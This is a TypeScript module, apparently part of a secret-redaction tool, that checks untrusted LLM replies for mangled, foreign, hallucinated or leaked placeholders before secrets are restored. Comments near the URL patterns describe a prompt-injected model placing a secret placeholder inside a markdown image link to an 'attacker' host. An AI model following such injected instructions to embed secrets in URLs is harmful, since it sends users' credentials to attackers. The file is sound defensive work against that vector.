// Return-path guard — Phase 2E.
//
// prepareForSend() protects what goes OUT. This protects what comes BACK. A
// model's reply is UNTRUSTED: it carries our placeholders, and the model can
// mangle them (`{{EMAIL_1_ab12}}` -> `{{EMAIL 1}}`), strip the unguessable tag,
// renumber/hallucinate them, translate the type, or emit a raw secret outright.
// If that slips through, rehydration silently breaks or a value lands in the
// wrong slot. inspectReply() classifies every anomaly BEFORE rehydration so the
// app can fail-closed or warn.
//
// Note on blast radius: scoped rehydration already refuses to resolve anything
// that isn't an allowed, known placeholder — so a 'foreign'/'unresolved'/
// 'mangled' token stays literal and leaks nothing. Those are CORRECTNESS signals
// (the reply is missing/garbled info, or the model misbehaved). 'leak' is the
// serious one: a raw secret the model put in its reply.

import { RedactionMap } from './map.ts'
import { residualScan } from './patterns.ts'

export type ReplyIssueKind =
  | 'foreign' // well-formed placeholder that resolves, but belongs to a different request (not in allow-set)
  | 'unresolved' // canonical shape but no such placeholder was issued (hallucinated, or tag stripped/altered)
  | 'mangled' // a `{{…}}` token whose shape the model changed, so it can never resolve
  | 'exfil' // a placeholder sits inside a link/image URL — rehydrating it there would send the secret out
  | 'leak' // raw secret-shaped content in the reply itself

export type ReplyIssue = {
  kind: ReplyIssueKind
  /** The offending token or a short snippet. */
  token: string
  /** Human-readable explanation, for the preview/warning UI. */
  detail: string
}

export type ReplyCheck = {
  /** true when no anomalies were found. */
  ok: boolean
  issues: ReplyIssue[]
}

// Canonical token body: TYPE_n_tag with only [A-Za-z0-9_]. Whitespace around it
// is tolerated (rehydrate tolerates it too), but not inside it.
const CANONICAL_BODY = /^[A-Za-z0-9_]+$/

// --- URL / link-destination contexts ---------------------------------------
// The classic AI-exfil vector: a (prompt-injected) model puts a placeholder
// inside an image or link URL — `![x](https://attacker/p?d={{KEY_1_tag}})`. If
// that placeholder is rehydrated, the real secret lands in the URL, and the
// moment the Markdown is displayed the image auto-loads (or the link is
// clicked) and the secret reaches the attacker's server. So a placeholder in
// any of these positions must NEVER resolve, and is flagged on the way back.
// Deliberately broad — over-refusing to rehydrate inside a URL is always safe.
const URL_CONTEXT_PATTERNS: RegExp[] = [
  /\b[a-zA-Z][a-zA-Z0-9+.\-]*:\/\/\S+/g, // scheme://...  (http, https, ftp, ws, ...)
  /\bmailto:\S+/gi,
  /\bdata:\S+/gi,
  /\bwww\.\S+/gi,
  /\]\(\s*[^)]*\)/g, // markdown link / image destination:  ](...)
  /<[^>\s]+>/g, // markdown autolink  <...>
  /^[ \t]*\[[^\]]+\]:[ \t]*\S+/gm, // reference-style link definition
  /\b(?:src|href|xlink:href|action|formaction|poster|cite|background|data)\s*=\s*(?:"[^"]*"|'[^']*'|[^\s>]+)/gi, // html attrs
  /url\(\s*[^)]*\)/gi, // css url(...)
]

/** Character ranges [start, end) that are URL / link-destination contexts. */
export function unsafeUrlRanges(text: string): Array<[number, number]> {
  const ranges: Array<[number, number]> = []
  for (const re of URL_CONTEXT_PATTERNS) {
    for (const m of text.matchAll(re)) {
      const start = m.index ?? 0
      ranges.push([start, start + m[0].length])
    }
  }
  return ranges
}

/** Is a character position inside any URL context range? */
export function inUnsafeUrl(ranges: Array<[number, number]>, pos: number): boolean {
  for (const [s, e] of ranges) if (pos >= s && pos < e) return true
  return false
}

function unresolvedDetail(token: string, vaultTag: string): string {
  if (!token.includes(vaultTag)) {
    return "the unguessable per-vault tag is missing or altered — can't be a real placeholder"
  }
  return 'no placeholder with this number was issued — possibly hallucinated'
}

/**
 * Inspect an untrusted model reply for placeholder/secret anomalies.
 *
 * @param text   the reply, still in the redacted domain (before rehydration)
 * @param allow  the placeholders issued for THIS request (scopes 'foreign')
 * @param map    the live redaction map (for resolution + the vault tag)
 * @param isEnabled  class predicate (so the leak scan matches policy)
 */
export function inspectReply(
  text: string,
  allow: Set<string>,
  map: RedactionMap,
  isEnabled: (cls: string) => boolean = () => true,
): ReplyCheck {
  const issues: ReplyIssue[] = []
  const seen = new Set<string>()

  // First: any placeholder sitting inside a URL/link destination is an exfil
  // attempt, regardless of whether it's an allowed, resolvable token (an allowed
  // one is exactly the danger — it would resolve to the real secret). Separate
  // pass with no dedup-skip, so a token that appears both safely AND in a URL is
  // still caught in its URL position.
  const urlRanges = unsafeUrlRanges(text)
  const exfilSeen = new Set<string>()
  for (const m of text.matchAll(/\{\{[^{}]*\}\}/g)) {
    if (!inUnsafeUrl(urlRanges, m.index ?? 0)) continue
    if (exfilSeen.has(m[0])) continue
    exfilSeen.add(m[0])
    const token = m[0].length > 48 ? m[0].slice(0, 48) + '…' : m[0]
    issues.push({
      kind: 'exfil',
      token,
      detail:
        'sits inside a link or image URL — rehydrating it there would send the secret to that address; refused (left unresolved)',
    })
  }

  for (const m of text.matchAll(/\{\{([^{}]*)\}\}/g)) {
    const raw = m[0]
    if (seen.has(raw)) continue
    seen.add(raw)

    const body = m[1].trim()
    if (CANONICAL_BODY.test(body)) {
      const ph = `{{${body}}}`
      const entry = map.resolve(ph)
      if (entry) {
        if (!allow.has(ph)) {
          issues.push({
            kind: 'foreign',
            token: ph,
            detail: 'belongs to a different request — refused (left unresolved)',
          })
        }
        // allowed + resolvable -> correct, no issue
      } else {
        issues.push({ kind: 'unresolved', token: ph, detail: unresolvedDetail(body, map.tag) })
      }
    } else {
      const token = raw.length > 48 ? raw.slice(0, 48) + '…' : raw
      issues.push({
        kind: 'mangled',
        token,
        detail: 'the model changed the placeholder shape — it can never resolve',
      })
    }
  }

  // raw secret-shaped content sitting in the reply (placeholders stripped first)
  for (const w of residualScan(text, isEnabled)) {
    issues.push({ kind: 'leak', token: w.snippet, detail: w.reason })
  }

  return { ok: issues.length === 0, issues }
}
